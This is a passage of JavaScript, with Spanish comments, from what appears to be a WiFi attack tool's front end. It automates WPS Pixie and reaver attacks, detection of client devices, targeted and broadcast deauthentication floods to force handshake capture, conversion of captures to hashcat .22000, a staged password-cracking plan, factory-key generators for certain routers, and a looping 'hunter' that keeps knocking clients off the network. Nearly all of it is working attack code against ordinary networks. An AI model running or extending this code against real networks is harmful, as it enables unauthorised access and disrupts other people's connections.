            : wpsRes && /M2D/i.test(String(wpsRes.message || ''))
              ? 'el AP respondió M2D (no concede PIN en este momento)'
              : 'sin PSK real';
          const pix = pixieRes && pixieRes.success ? ' Pixie: ' + pixieRes.message : '';
          window.flowResult && window.flowResult(`WPS: sin PSK real — ${why}.${pix} Modo solo WPS: no se lanza el cazador automático.`);
          renderHero();
          return; // Solo WPS: no continuar con handshake ni cazador automático
        }
        if (pixieRes && pixieRes.success) {
          window.flowResult && window.flowResult('🔑 WPS Pixie: ' + pixieRes.message + ' Se continúa con el handshake.');
        }
        // Fase Linux automática: reaver en WSL2 (AIC si está disponible, RT73 si
        // el AIC no lo está; solo 2,4 GHz). Config `linux.autoReaver` y
        // `linux.reaverSeconds`. Si devuelve PSK/PIN se reporta tal cual.
        const linuxCfg = (window._appConfig && window._appConfig.linux) || {};
        if (!window._simpleStop && !wpsHadPin && !wpsCancelled && linuxCfg.autoReaver !== false && ch && ch <= 14) {
          const lsecs = linuxCfg.reaverSeconds || 90;
          const stopBtn = $('aic-wps-stop');
          window._aicWpsLoopBusy = true;
          if (stopBtn) stopBtn.disabled = false;
          try {
            log('[linux] Fase Linux automática: reaver (Pixie) en WSL2, ' + lsecs + ' s…', 'info');
            const lr = await linuxReaverAutomated({ bssid, channel: ch, pin: null, pixie: true, seconds: lsecs });
            if (lr && lr.psk) {
              log('✅ Linux reaver: PSK ' + lr.psk, 'ok');
              cracked = true;
              hashFile = null;
              window.flowResult && window.flowResult('✅ Linux reaver: PSK ' + lr.psk + (lr.pin ? ' (PIN ' + lr.pin + ')' : ''));
              renderHero();
              return;
            }
            if (lr && lr.pin) {
              log('🔑 Linux reaver: PIN ' + lr.pin, 'ok');
              window.flowResult && window.flowResult('🔑 Linux reaver: PIN ' + lr.pin + ' (sin PSK de red)');
            } else {
              log('[linux] ' + ((lr && lr.message) || 'sin resultado'), 'info');
            }
          } catch (e) {
            log('[linux] ' + e, 'warn');
          } finally {
            window._aicWpsLoopBusy = false;
            if (stopBtn) stopBtn.disabled = true;
          }
        }
        log('[WPS] WPS nativo no obtuvo PSK; se continúa con la captura/crack normal.', 'info');
      }
      if (attackMode === 'wps') {
        log('[WPS] Modo solo WPS: falta BSSID/SSID/canal para lanzar el ataque.', 'error');
        window.flowResult && window.flowResult('WPS: selecciona una red con BSSID/SSID/canal.');
        renderHero();
        return;
      }
      if (!wantHandshake) {
        return;
      }
    } else {
      ssid = valOrEmpty($('ultra-ssid')?.value) || '';
      bssid = valOrEmpty($('ultra-bssid')?.value) || '';
      log(`[material] Sin red seleccionada. Usando SSID='${ssid || ''}' BSSID='${bssid || ''}' para el plan (hints/keygen si aplican).`, 'info');
    }
    // 1.0.118: no reutilizar material auto-rellenado de OTRA red. Medido
    // 2026-12-12: `ultra-hash` conservaba el .22000 de sagemcomDEF0 y atacar
    // MIWIFI imprimía «Usando hash .22000 existente» (sin capturar) y luego
    // crackeaba el PMKID ajeno. Se descarta y se captura de nuevo.
    if (providedHash && shouldDropMaterial(providedHash, bssid, ssid)) {
      const org = materialOriginFor(providedHash);
      log(`[material] Ignorado .22000 de otra red (${(org && (org.ssid || org.bssid)) || '?'}): ${providedHash}. Se captura de nuevo para ${ssid || bssid}.`, 'warn');
      forgetMaterialPath(providedHash);
      providedHash = '';
    }
    if (providedPcap && shouldDropMaterial(providedPcap, bssid, ssid)) {
      const org = materialOriginFor(providedPcap);
      log(`[material] Ignorada captura de otra red (${(org && (org.ssid || org.bssid)) || '?'}): ${providedPcap}. Se captura de nuevo para ${ssid || bssid}.`, 'warn');
      forgetMaterialPath(providedPcap);
      providedPcap = '';
    }
    renderTargetBar();

    // 1) Perfil (informativo, solo si hay BSSID conocido)
    if (bssid) {
      setStage('Perfilando objetivo…', 10);
      try {
        const prof = await window.__invoke('profile_target', { bssid });
        if (prof) log(`[perfil] ${prof.ssid || ssid}: ${prof.title} — ${prof.detail || ''}`, 'info');
      } catch (e) { log('[perfil] ' + e, 'warn'); }
    }
    if (window._simpleStop) throw new Error('cancelado');

    // 2) Keygen detect (informativo; verificación real en el plan si hay hash)
    if (ssid) {
      try {
        const det = await window.__invoke('keygen_detect', { ssid });
        if (det && det.success) log(`[keygen] ${det.output}`, 'ok');
        else log(`[keygen] ${det && (det.output || det.stderr) || 'sin algoritmo de claves de fábrica conocido'}`, 'info');
      } catch (e) { log('[keygen detect] ' + e, 'warn'); }
    }

    // Material existente: omite captura (y conversión si ya es .22000)
    if (providedHash) {
      hashFile = providedHash;
      log(`[material] Usando hash .22000 existente: ${hashFile} (se omite captura/conversión).`, 'ok');
      const uhf = $('ultra-hash'); if (uhf) uhf.value = hashFile;
    } else if (providedPcap) {
      natPcap = providedPcap;
      log(`[material] Usando captura existente: ${natPcap} (se omite captura; se convertirá a .22000).`, 'ok');
    } else {
      // 3) Adaptador + monitor + captura nativa (Npcap)
      setStage('Buscando adaptador con modo monitor…', 18);
      let aicOnly = false;
      try {
        // 1.0.109: con la AIC atrapada en WinUSB no hay adaptadores que
        // detectar; _ensureAdapterForAttack restaura el vendor una vez y
        // re-detecta antes de rendirse (si no, ni la ruta AIC se intentaba).
        const detRoles = await window._ensureAdapterForAttack();
        const adapters = detRoles.adapters;
        const roles = detRoles.roles;
        const ad = roles.monitor;
        aicOnly = !ad && window.uifipillIsAic(roles.any);
        // 1.0.114: con AIC presente se prefiere SIEMPRE su handshake de
        // 1 paso probado, aunque haya monitor (RT73): la ruta burst exige
        // TX por RT3070 preparado y sin él el ataque moría en pasivo
        // (medido 2026-12-11 22:56: TP-Link por AIC ayer sí, hoy con RT73
        // enchufada no). El monitor queda para PMF/medicion.
        const hasAic = adapters.some(a => window.uifipillIsAic(a));
        if (ad && !hasAic) {
          natGuid = ad.guid.trim();
          setStage(`Activando modo monitor (${ad.chipset || ad.name || 'adaptador'})…`, 22);
          try {
            await window.confirmStep('IA: activar monitor (iface ' + natGuid + ', canal ' + (ch || 'auto') + ') antes de capturar.');
const m = await window.__invoke('activate_monitor', { ifaceGuid: natGuid, channel: ch || null });
            log(`[monitor] ${m && (m.message || JSON.stringify(m))}`, m && m.success ? 'ok' : 'warn');
            // activate_monitor deja el canal cacheado en CH1: fijarlo de verdad
            // antes de la captura, o se captura 60s en el canal equivocado.
            if (m && m.success && ch) {
              try {
                const sc = await window.__invoke('set_monitor_channel', { ifaceGuid: natGuid, channel: ch });
                log('[monitor] fijar canal CH' + ch + ': ' + ((sc && sc.message) || 'sin confirmación'), (sc && sc.success) ? 'ok' : 'warn');
              } catch (e) { log('[monitor] set_monitor_channel: ' + e, 'warn'); }
            }
            if (!(m && m.success) && !ad.monitor_active) {
              log('[monitor] No se confirmó monitor; se intentará captura si el adaptador ya estaba listo.', 'warn');
            }
          } catch (e) {
            log('[monitor] ' + e, 'warn');
          }
        } else if (aicOnly || hasAic) {
          // AIC8800D80: monitor Npcap = 0 tramas (medido). La vía real es
          // `aic_handshake` (deauth + EAPOL + .22000, WinUSB/UAC); el crack lo
          // hace después el plan dirigido.
          log(hasAic && ad
            ? '[AIC] AIC8800D80 presente junto a monitor: se prefiere el handshake de 1 paso probado por WinUSB.'
            : '[AIC] Única radio = AIC8800D80 (monitor sin RX medido). Se usa el handshake de 1 paso por WinUSB.', 'warn');
          if (bssid && ssid && ch) {
            setStage('Handshake AIC (deauth + EAPOL + .22000)…', 30);
            // 1.0.108: reintentos VARIADOS dentro del mismo Atacar (antes un
            // solo intento 8/8/12: si el cliente tardaba o el burst no
            // bastaba había que pulsar Atacar de nuevo a mano). Para al
            // lograr material, al detener o ante objetivo inválido.
            const aicVariants = [
              {},
              { count: 16, observeSecs: 25 },
              { count: 24, scanSecs: 15, observeSecs: 25 },
            ];
            let r = null;
            for (let vi = 0; vi < aicVariants.length; vi++) {
              if (window._simpleStop) break;
              if (vi > 0) log('[AIC] reintento variado ' + (vi + 1) + '/' + aicVariants.length + ' (count=' + (aicVariants[vi].count || 8) + ', observe=' + (aicVariants[vi].observeSecs || 12) + 's, scan=' + (aicVariants[vi].scanSecs || 8) + 's)…', 'warn');
              r = await window.runAicHandshake(Object.assign({ bssid, ssid, channel: ch, forceFresh: vi > 0 }, aicVariants[vi]));
              // Cont. 111: los intentos manuales sin efecto cuentan para el
              // MISMO tope de 3 que para el cazador (1.0.105). Antes el
              // manual gastaba sus 3 variantes y el `finally` lanzaba el
              // cazador con el contador a 0, que repetía otras 3 tandas
              // idénticas (~12 min) antes de parar.
              if (r && r.success) {
                window._aicNoEffectStreak = 0;
                break;
              }
              if (r && /sin efecto observado/i.test(String(r.message || ''))) {
                window._aicNoEffectStreak = (parseInt(window._aicNoEffectStreak, 10) || 0) + 1;
              } else if (r) {
                window._aicNoEffectStreak = 0;
              }
              if (r && /Ataque bloqueado|sin BSSID válido/i.test(String(r.message || ''))) break;
            }
            // Solo heredar el .22000 si hay material real (success + no vacio).
            // Antes se ponia la ruta aunque no se hubiera generado hash y el
            // crack luego fallaba con "No existe el hash"/"0 lineas WPA*".
            if (r && r.hash22000 && r.success) {
              hashFile = r.hash22000;
              markMaterialOrigin(hashFile, bssid, ssid);
              const uh = $('ultra-hash'); if (uh) uh.value = hashFile;
              const cx = $('crack-hash'); if (cx) cx.value = hashFile;
              const ih = $('insp-hash'); if (ih) ih.value = hashFile;
            } else if (r && r.hash22000) {
              // no heredar la ruta; el crack NO debe correr sobre un .22000 vacio
              hashFile = hashFile || '';
            }
            // Solo "crackeado" si el backend lo confirma (success). La ruta
            // .cracked se devuelve aunque hashcat falle (OpenCL ausente) y el
            // fichero quede vacio: NO debe contar como clave encontrada.
            if (r && r.success && r.cracked) cracked = true;
            if (r && r.crack_timed_out) aicCrackTimedOut = true;
            if (r && r.crack_attempted) aicCrackAttempted = true; // 1.0.108
            if (!r || !r.success) log('[AIC] sin material en este intento; pulsa Atacar para reintentar (cliente o clientless).', 'warn');
          } else {
            log('[AIC] falta SSID o canal: el handshake de 1 paso necesita ambos (red oculta: escribe el SSID).', 'warn');
          }
        } else {
          log('Sin adaptador con modo monitor/Npcap compatible. No se puede capturar de forma pasiva nativa.', 'warn');
          log('Sugerencia: conecta un adaptador compatible, usa la UI avanzada (USB crudo WinUSB / Npcap nativo), o proporciona un .22000/.pcap (p.ej. de Pwnagotchi).', 'info');
        }
      } catch (e) { log('[adaptadores] ' + e, 'warn'); }
      if (window._simpleStop) throw new Error('cancelado');

      // P6 (2026-11-26): el botón Atacar era 100% pasivo: capturaba sin
      // transmitir deauth → sin M1/M2 jamás (cliente idle) → 0 hashes. Ahora,
      // con objetivo conocido, arranca la ráfaga de deauth (watcher concurrente
      // + parada en `eapol-detected`) y si obtuvo M1+M2 hereda su .22000.
      // Si la ráfaga falla/no hay material, sigue a la captura pasiva honesta.
      if (bssid && natGuid && !hashFile && !natPcap) {
        setStage('Deauthing + capturando EAPOL (CH ' + (ch || '?') + ')…', 28);
        try {
          // FIX 2026-11-26: detectar el CLIENTE REAL y usar deauth DIRIGIDO.
          // El broadcast (FF:FF:...) es ignorado por muchos móviles modernos;
          // medido en red real: un móvil enviaba 26 Null frames (subtype 4)
          // y detect_clients antes los descartaba → "0 clientes" → se emitía
          // solo broadcast → el móvil nunca se reconectaba → 0 EAPOL.
          let targetMac = null;
          try {
            const cs = await window.__invoke('detect_clients', { ifaceGuid: natGuid, bssid, durationSecs: 20 });
            const knownBssids = new Set((lastNets || []).map(n => String(n.bssid || '').toUpperCase()));
            const realClients = ((cs && cs.clients) || [])
              .map(m => String(m).toUpperCase())
              .filter(m => /^([0-9A-F]{2}:){5}[0-9A-F]{2}$/.test(m) && !knownBssids.has(m));
            if (realClients.length) {
              targetMac = realClients[0];
              log('[deauth-atacar] cliente real detectado: ' + targetMac + ' → deauth DIRIGIDO.', 'ok');
            } else {
              log('[deauth-atacar] ' + ((cs && cs.message) || 'sin clientes') + ' → deauth BROADCAST (fallback).', 'warn');
            }
          } catch (e) { log('[deauth-atacar] detect_clients: ' + e + ' → broadcast', 'warn'); }
          const burst = await window.deauthBurst({ bssid, ssid, channel: ch, target_mac: targetMac, _hunter: false, sustained: false, watch_secs: 90 });
          log('[deauth-atacar] ' + ((burst && burst.message) || 'sin resultado'), burst && burst.success ? 'ok' : 'warn');
          if (burst && burst.success && burst.output_file) {
            hashFile = burst.output_file;
            markMaterialOrigin(hashFile, bssid, ssid);
            const uhf = $('ultra-hash'); if (uhf) uhf.value = hashFile;
            const cxf = $('crack-hash'); if (cxf) cxf.value = hashFile;
            const ihf = $('insp-hash'); if (ihf) ihf.value = hashFile;
            log('[convert] heredado del burst deauth: ' + burst.output_file, 'ok');
          }
        } catch (e) { log('[deauth-atacar] ' + e, 'warn'); }
      }
      // P6 (2026-11-26): si el burst deauth anterior (línea 3143) ya consiguió
      // .22000 (hashFile fue establecido), omitimos la captura pasiva de 60s para
      // evitar trabajo redundante y seguir directo al crack.
      if (natGuid && !hashFile) {
        const dur = 60;
        setStage(`Capturando ${dur}s (CH ${ch || 'auto'}, pasivo)…`, 30);
        log(`[captura] native_capture ${dur}s · GUID ${natGuid} · CH ${ch || '?'} (requiere modo monitor; sin inyección en Npcap).`, 'info');
        try {
          await window.confirmStep('IA: capturar en ' + natGuid + ' durante ' + dur + 's (handshake/PMKID) — ¿ejecutar?');
const cap = await window.__invoke('native_capture', { ifaceGuid: natGuid, durationSecs: dur });
          log(`[captura] ${cap.message} (packets=${cap.packets}, dlt=${cap.datalink} ${cap.datalink_name || ''})`, cap.success ? 'ok' : 'error');
          if (cap.success && cap.output_file) {
            natPcap = cap.output_file;
            const conv = $('convert-native-pcap'); if (conv) conv.value = natPcap;
          }
          if (!cap.success || !cap.packets) {
            log('Sin paquetes útiles: comprueba monitor activo, canal del AP y tráfico de clientes. Sin inyección no se puede forzar handshake.', 'warn');
          }
        } catch (e) { log('[captura] ' + e, 'error'); }
      }
      if (window._simpleStop) throw new Error('cancelado');
    }

    // 4) Convertir a .22000
    if (!hashFile && natPcap) {
      setStage('Convirtiendo captura a .22000…', 55);
      try {
        const conv = await window.__invoke('pcap_to_22000', { pcapPath: natPcap });
        (conv.messages || []).forEach(m => log('[convert] ' + m, 'info'));
        if (conv.success && conv.hash_count > 0) {
          hashFile = conv.output_file;
          markMaterialOrigin(hashFile, bssid, ssid);
          log(`[convert] OK: ${conv.hash_count} hash(es) (PMKID=${conv.pmkid_count} handshake=${conv.handshake_count}) → ${hashFile}`, 'ok');
          const uh = $('ultra-hash'); if (uh) uh.value = hashFile;
          const cx = $('crack-hash'); if (cx) cx.value = hashFile;
          const ih = $('insp-hash'); if (ih) ih.value = hashFile;
        } else {
          log('Sin PMKID/EAPOL en la captura. Sin tráfico de clientes en el canal correcto no hay hash crackeable.', 'warn');
        }
      } catch (e) { log('[convert] ' + e, 'error'); }
    }
    if (window._simpleStop) throw new Error('cancelado');

    // 5) Crack (plan dirigido real, bg, cancelable)
    if (cracked && hashFile) log('[crack] omitido: el handshake AIC ya obtuvo y crackeó el material.', 'ok');
    // 1.0.107: auto-crack AIC cortado por timeout (5 min, con drenaje): no
    // relanzar el mismo plan aquí (doble plan + waiters cruzados).
    if (hashFile && !cracked && aicCrackTimedOut) log('[crack] omitido: el auto-crack AIC ya probó 5 min y se cortó por timeout; el material queda en ' + hashFile + ' (relánzalo desde el panel de crack si quieres seguir).', 'warn');
    // 1.0.108: si el auto-crack AIC ya ejecutó el plan completo en este
    // ataque (sin timeout), relanzarlo aquí repetía minutos de GPU.
    if (hashFile && !cracked && !aicCrackTimedOut && aicCrackAttempted) log('[crack] omitido: el auto-crack AIC ya ejecutó el plan completo en este ataque sin encontrar la clave; no se relanza (material en ' + hashFile + ').', 'warn');
    if (hashFile && !cracked && !aicCrackTimedOut && !aicCrackAttempted) {
      try {
        const s = await window.__invoke('inspect_hash', { hashPath: hashFile });
        if (!s || (!(s.total > 0) && !((s.pmkid || 0) > 0) && !((s.challenge || 0) > 0))) {
          log('[crack] saltado: el .22000 no tiene lineas WPA*01/WPA*02 validas (' + hashFile + ').', 'warn');
          hashFile = '';
        } else {
          log('[inspect] total=' + s.total + ' PMKID=' + s.pmkid + ' challenge=' + s.challenge + ' authorized=' + s.authorized + ' ESSID=' + ((s.essids||[]).join(',')||'?'), 'info');
        }
      } catch (e) {
        log('[inspect] ' + e + ' - no se lanza el crack sobre un .22000 no legible.', 'warn');
        hashFile = '';
      }
      if (hashFile) {
      setStage('Probando contraseñas (plan dirigido)…', 65);
      log('[crack] Plan dirigido: keygen (si aplica) → diccionarios (objetivo + rockyou) → híbridos → máscaras (incl. patrón del SSID) → PCFG (visible pero fuera del plan automático: ~15 h orientativo, depende de la GPU) → candidatas detectadas → externo opcional. Se detiene en .cracked real y no repite etapas ya agotadas para este AP.', 'info');
      currentAttackId = 'crack_plan';
      if (!attackIsBusy()) setAttackRunning(true, 'Probando contraseñas (plan dirigido)…');
      try {
        await window.confirmStep('IA: lanzar crack plan en ' + hashFile + ' para ' + (ssid || bssid || 'objetivo') + ' (acción destructiva) — ¿ejecutar?');
        // 1.0.105 guarda anti-duplicado: si el auto-crack AIC ya dejó un
        // `.cracked` matching, el preview lo dice y no se relanza el plan
        // (doble plan + espera colgada medidos 2026-12-10 23:17).
        let alreadyCracked = false;
        try {
          const prev = await window.__invoke('crack_plan_preview', { hashFile, ssid: ssid || '', bssid: bssid || '', externalGenerator });
          alreadyCracked = !!(prev && prev.cracked_already);
        } catch (e) { /* sin preview: se intenta el plan igual */ }
        if (alreadyCracked) {
          cracked = true;
          log('[crack] omitido: ya existe .cracked matching para este .22000 (preview).', 'ok');
        } else {
          // Registrar la espera ANTES de invocar (1.0.105): un plan
          // ya-crackeado emite attack-completed en ms y el waiter tardío
          // lo perdía para siempre (waitForAttack sin timeout aquí).
          const doneP = waitForAttack('crack_plan', 60 * 60 * 1000);
          const r = await window.__invoke('crack_plan_run_bg', { hashFile, ssid: ssid || '', bssid: bssid || '', externalGenerator });
          log(`[crack] Plan en ejecución (${r.stages} etapas).`, 'info');
          const done = await doneP;
          if (done && done.timeout) {
            // 1.0.107 red de seguridad: sin completion en 60 min se cancela
            // y el finally desbloquea (antes: espera eterna + flag pegado).
            try { await window.__invoke('crack_plan_cancel'); } catch (e) {}
            log('[crack] Espera del plan agotada (60 min) sin completion del backend: se cancela el plan y se desbloquea la UI.', 'warn');
          } else if (done && done.p) {
            cracked = !!done.p.success;
            const summary = done.p.stdout || '';
            if (summary) log(`[crack] resultado:\n${summary}`, cracked ? 'ok' : 'warn');
            if (cracked) {
              const m = summary.match(/CRACKED:\s*(.+)/);
              if (m) log(`✅ CONTRASEÑA ENCONTRADA: ${m[1].trim()}`, 'ok');
            } else if (/Plan cancelado\./.test(summary)) {
              // 1.0.120: el plan se canceló (Detener/cambio de objetivo); no
              // decir «sin coincidencia» cuando no se agotaron las etapas.
              log('[crack] Plan cancelado (no se completaron las etapas).', 'warn');
            } else if (!window._simpleStop) {
              log('Sin coincidencia con las etapas disponibles. Puedes añadir rockyou.txt/reglas, un .txt de candidatas (p.ej. PassGAN/PassGPT) en tools/ o hashcat v8+ (PCFG).', 'warn');
            }
          } else if (window._simpleStop || (done && done.detenido)) {
            log('[crack] Plan detenido.', 'warn');
          } else {
            log('[crack] Plan terminó sin resultado claro.', 'warn');
          }
        }
      } catch (e) { log('[crack] ' + e, 'error'); }
      if (currentAttackId === 'crack_plan') currentAttackId = null;
    }
    } else if (!cracked) {
      // 1.0.120: este branch también se ejecutaba con material ya capturado
      // (timeout del auto-crack o plan completo sin clave) y decía «Sin hash
      // crackeable», que era falso. El motivo real ya se avisó arriba.
      if (hashFile) {
        log('[crack] etapa omitida: hay material en ' + hashFile + ' y ya se intentó en este ataque (ver aviso anterior); no se relanza otro plan aquí.', 'warn');
      } else {
        log('Sin hash crackeable: no se ejecuta el crack. Requisitos: captura con PMKID/handshake en el canal del AP (o proporciona un .22000/.pcap, p.ej. de Pwnagotchi).', 'warn');
      }
      if (ssid) {
        try {
          const det = await window.__invoke('keygen_detect', { ssid });
          if (det && det.success) {
            setStage('Generando candidatos de fábrica (sin hash)…', 75);
            let kg = null;
            if (/thomson/i.test(det.output || '')) {
              kg = await window.__invoke('thomson_run', { ssid, bssid, maxKeys: 5 });
            } else if (/comtrend/i.test(det.output || '')) {
              kg = await window.__invoke('keygen_run', { ssid, bssid });
            }
            if (kg) log(kg.output || kg.stderr, kg.success ? 'ok' : 'warn');
            log('Candidatos de fábrica generados (sin verificación offline: no hay .22000). Si consigues un hash, el plan los probará.', 'info');
          }
        } catch (e) { log('[keygen] ' + e, 'warn'); }
      }
    }
  } catch (e) {
    if (String(e).includes('cancelado') || window._simpleStop) log('Ataque detenido por el usuario.', 'warn');
    else log('Error en ataque: ' + e, 'error');
  } finally {
    const stopped = !!window._simpleStop;
    if ($('simple-stage')) $('simple-stage').textContent = cracked ? 'Clave encontrada' : (stopped ? 'Detenido' : 'Terminado');
    window._simpleOrchestrating = false;
    if (currentAttackId === 'simple_attack' || currentAttackId === 'crack_plan') currentAttackId = null;
    setAttackRunning(false);
    showProgress(false);
    updateProgress(cracked ? 100 : 0, cracked ? 'Clave encontrada' : (stopped ? 'Detenido' : 'Fin'));
    await restoreRadioAfterAttack();
    // Auto-caza EAPOL: tras el ataque (si no se capturó clave), sigue en bucle
    // DESAUTENTICANDO y buscando EAPOL hasta que el usuario pulse Detener.
    // Cont. 111: si el propio ataque manual ya juntó 3 intentos seguidos con
    // deauth sin efecto (reassoc=0), el cazador NO se lanza ni se reanuda:
    // repetiría las mismas variantes contra el mismo diagnóstico inútil
    // (tope 1.0.105). El contador se conserva; un Atacar posterior lo
    // resetea si logra material o falla por otro motivo.
    const noEffectCap = !cracked && !stopped && (parseInt(window._aicNoEffectStreak, 10) || 0) >= 3;
    const postAttack = afterAttackPlan({ cracked, stopped, noEffectCap, attackMode });
    if (postAttack === 'wps-only') {
      // Modo Solo WPS: el intento WPS fue el ataque. No se lanza ni se reanuda
      // el cazador automático (ni siquiera si estaba pausado antes del clic).
      log('[WPS] Modo solo WPS: no se lanza ni se reanuda el cazador automático tras el intento WPS. Revisa el log (asociación/M2D/tope) o cambia a Auto/handshake para continuar.', 'info');
      window._hunterPaused = false;
      window._hunterPausedAic = false;
      try { clearScheduledResume(); } catch (e) { /* sin reanudación pendiente */ }
    } else if (postAttack === 'start-auto-hunt') {
      const started = await window.maybeStartAutoHunt(bssid, ssid, ch);
      if (started) log('[auto-caza] cazador en bucle: sigue intentando deauth + watcher EAPOL.', 'ok');
    } else if (postAttack === 'no-effect-cap') {
      log('[auto-caza] ' + window._aicNoEffectStreak + ' intentos seguidos con deauth sin efecto (reassoc=0): no se lanza el cazador en bucle sobre el mismo diagnóstico. Revisa PMF del cliente/AP, canal o banda; pulsa Atacar para reintentar manualmente.', 'warn');
      window._hunterPaused = false;
      window._hunterPausedAic = false;
      try { clearScheduledResume(); } catch (e) { /* sin reanudación pendiente */ }
    } else {
      resumeHunterIfPaused();
    }
    log(cracked
        ? '✅ Ataque finalizado: clave encontrada (ver logs/.cracked).'
        : (stopped
            ? '⏹ Ataque detenido.'
            // NO confundir con `[cazador-aic]`: este mensaje es del ataque manual
            // (simpleAttack); el cazador automático sigue en `[cazador-aic]`.
            : (window._aicHuntActive
                ? 'Ataque manual finalizado; [cazador-aic] sigue en bucle (Detener para pararlo).'
                : 'Ataque finalizado. Revisa los logs: captura/hash/candidatas determinan el resultado.')),
        cracked ? 'ok' : 'warn');
  }
};

window.simplePwnagotchiKit = async function () {
  const bssid = (getSelectedBssid && getSelectedBssid()) || valOrEmpty(($('attack-bssid') || {}).value) || valOrEmpty($('ultra-bssid')?.value) || '';
  const n = lastNets.find(x => (x.bssid || '').toUpperCase() === bssid.toUpperCase()) || {};
  const ssid = valOrEmpty($('ultra-ssid')?.value) || (n.ssid && !/oculta/i.test(n.ssid) ? n.ssid : '') || (window._profile && window._profile.ssid) || '';
  const ch = parseInt(n.channel) || selectedChannel() || null;
  try {
    const r = await window.__invoke('gen_pwnagotchi_kit', { ssid: ssid || null, bssid: bssid || null, channel: ch });
    const text = (r && (r.output || r.stdout)) || String(r || '');
    log('[Pwnagotchi kit]\n' + text, 'info');
    const out = $('ultra-plan-out'); if (out) out.textContent = text;
  } catch (e) {
    log('[Pwnagotchi kit] ERROR: ' + e, 'error');
  }
};

window.simpleStop = async function () {
  window._huntAllStop = true; // E0-29: corta también la caza masiva
  clearAutoMeasureTimer(); // F2 cont.88: no empezar mediciones pendientes tras Detener
  try { if (window.stopClientsScan) window.stopClientsScan(); } catch (e) { /* no bloquear el resto */ } // F2 cont.88
  const hadAicHunter = !!window._aicHuntActive;
  stopHunter('Detener');
  if (hadAicHunter) {
    log('[cazador-aic] detenido solicitado: el intento en curso terminará solo (la captura AIC ya lanzada no se puede matar desde JS) y no habrá más intentos.', 'warn');
  }
  window._simpleStop = true;
  window._autoStop = true;
  log('Detener solicitado por el usuario.', 'warn');
  if ($('simple-stage')) $('simple-stage').textContent = 'Deteniendo…';
  try { await window.__invoke('crack_plan_cancel'); } catch {}
  // 1.0.107: resolver al instante cualquier espera de crack en curso
  // (auto-crack/etapa 5) para que Detener nunca quede colgado de un evento.
  try { if (window._resolveAttackWaiters) window._resolveAttackWaiters(); } catch (e) {}
  try { await window.__invoke('aic_wps_cancel'); } catch {}
  try { if (currentAttackId) await window.cancelCurrentAttack(); } catch {}
  // native_capture es síncrona (~60s) y no cancelable; el cierre se normaliza al terminar el paso.
};

// El gatillo EAPOL (dos antenas) se eliminó por completo en 1.0.12: UI, JS y
// backend (wpa2_trigger.rs + comandos). El flujo de ataque no lo usaba.

// ── E0-16: Plan de candidatas (ultra simple) ───────────────────────────
function ultraFillFromTarget() {
  const bssid = (getSelectedBssid && getSelectedBssid()) || valOrEmpty(($('attack-bssid') || {}).value) || '';
  const opt = $('attack-bssid')?.options[$('attack-bssid')?.selectedIndex]?.text || '';
  const ssid = (window._profile && window._profile.ssid) || opt.split('·')[0]?.trim() || '';
  if (bssid && !$('ultra-bssid').value) $('ultra-bssid').value = bssid;
  if (ssid && !$('ultra-ssid').value) $('ultra-ssid').value = ssid;
  // Hereda el hash generado por el paso C / conversión si existe
  const conv = valOrEmpty(($('convert-native-pcap') || {}).value);
  if (conv && !$('ultra-hash').value) {
    const base = conv.replace(/\.pcapng?$/i, '');
    if (base && base !== conv) $('ultra-hash').value = base + '.22000';
  }
  const chash = valOrEmpty(($('crackx-hash') || {}).value) || valOrEmpty(($('crack-hash') || {}).value);
  if (chash && !$('ultra-hash').value) $('ultra-hash').value = chash;
}

window.ultraPlanPreview = async function () {
  ultraFillFromTarget();
  const hashFile = valOrEmpty($('ultra-hash').value);
  const ssid = valOrEmpty($('ultra-ssid').value) || '';
  const bssid = valOrEmpty($('ultra-bssid').value) || '';
  const externalGenerator = valOrEmpty($('ultra-external')?.value) || null;
  const out = $('ultra-plan-out');
  if (!hashFile) { log('Plan: indica el archivo .22000.', 'warn'); if (out) out.textContent = 'Falta el archivo .22000.'; return; }
  try {
    const plan = await window.__invoke('crack_plan_preview', { hashFile, ssid, bssid, externalGenerator });
    const lines = [];
    lines.push(`Hash: ${plan.hash_file}`);
    lines.push(`SSID: ${plan.ssid || '(vacío)'}  BSSID: ${plan.bssid || '(vacío)'}`);
    if (plan.profile) {
      const p = plan.profile;
      const ks = (p.keyspace != null) ? ` ~${p.keyspace.toLocaleString()} candidatas` : ' keyspace desconocido';
      lines.push(`Perfil: ${p.vendor} — ${p.matched_by} · confianza ${p.confidence} · ${p.verdict}${ks}`);
      if (p.note) lines.push(`  ${p.note}`);
      if (p.source) lines.push(`  Fuente: ${p.source}`);
    }
    if (plan.surrender) {
      const s = plan.surrender;
      lines.push(`Rendición: ${s.surrender ? 'SÍ' : 'no'} — ${s.reason}`);
      if (s.recommendation) lines.push(`  Recomendación: ${s.recommendation}`);
    }
    if (plan.cracked_already) lines.push('⚠️ Ya existe .cracked para este hash (ya está resuelto).');
    lines.push('Etapas (en orden):');
    (plan.stages || []).forEach((s, i) => {
      const ks = (s.keyspace != null) ? ` ~${s.keyspace.toLocaleString()} candidatas` : '';
      const st = s.enabled ? 'LISTA' : 'OMITIDA';
      const why = s.skip_reason ? ` — ${s.skip_reason}` : ` — ${s.why}`;
      lines.push(`${i + 1}. [${st}] ${s.label}${ks}${why}`);
    });
    if (out) out.textContent = lines.join('\n');
    flowResult(lines.join('\n'));
    log(`[plan] ${ (plan.stages||[]).length } etapa(s) preparadas.`, 'info');
  } catch (e) {
    log(`[plan] ERROR: ${e}`, 'error');
    if (out) out.textContent = 'Error: ' + e;
  }
};

window.ultraPlanRun = async function () {
  ultraFillFromTarget();
  const hashFile = valOrEmpty($('ultra-hash').value);
  const ssid = valOrEmpty($('ultra-ssid').value) || '';
  const bssid = valOrEmpty($('ultra-bssid').value) || '';
  const externalGenerator = valOrEmpty($('ultra-external')?.value) || null;
  const out = $('ultra-plan-out');
  if (!hashFile) { log('Plan: indica el archivo .22000.', 'warn'); if (out) out.textContent = 'Falta el archivo .22000.'; return false; }
  if (!claimAttack('crack_plan')) return false;
  showProgress(true);
  setAttackRunning(true, 'Probando contraseñas (plan dirigido)…');
  if (out) out.textContent = 'Ejecutando plan dirigido… (mira el log en tiempo real)';
  try {
    const r = await window.__invoke('crack_plan_run_bg', { hashFile, ssid, bssid, externalGenerator });
    log(`[plan] Lanzado (${r.stages} etapas).`, 'info');
    // La UI se desbloquea en attack-completed (listener global); aquí solo confirmamos arranque.
    return true;
  } catch (e) {
    log(`[plan] ERROR al iniciar: ${e}`, 'error');
    if (out) out.textContent = 'Error: ' + e;
    if (currentAttackId === 'crack_plan') currentAttackId = null;
    setAttackRunning(false);
    showProgress(false);
    return false;
  }
};

window.ultraPlanCancel = async function () {
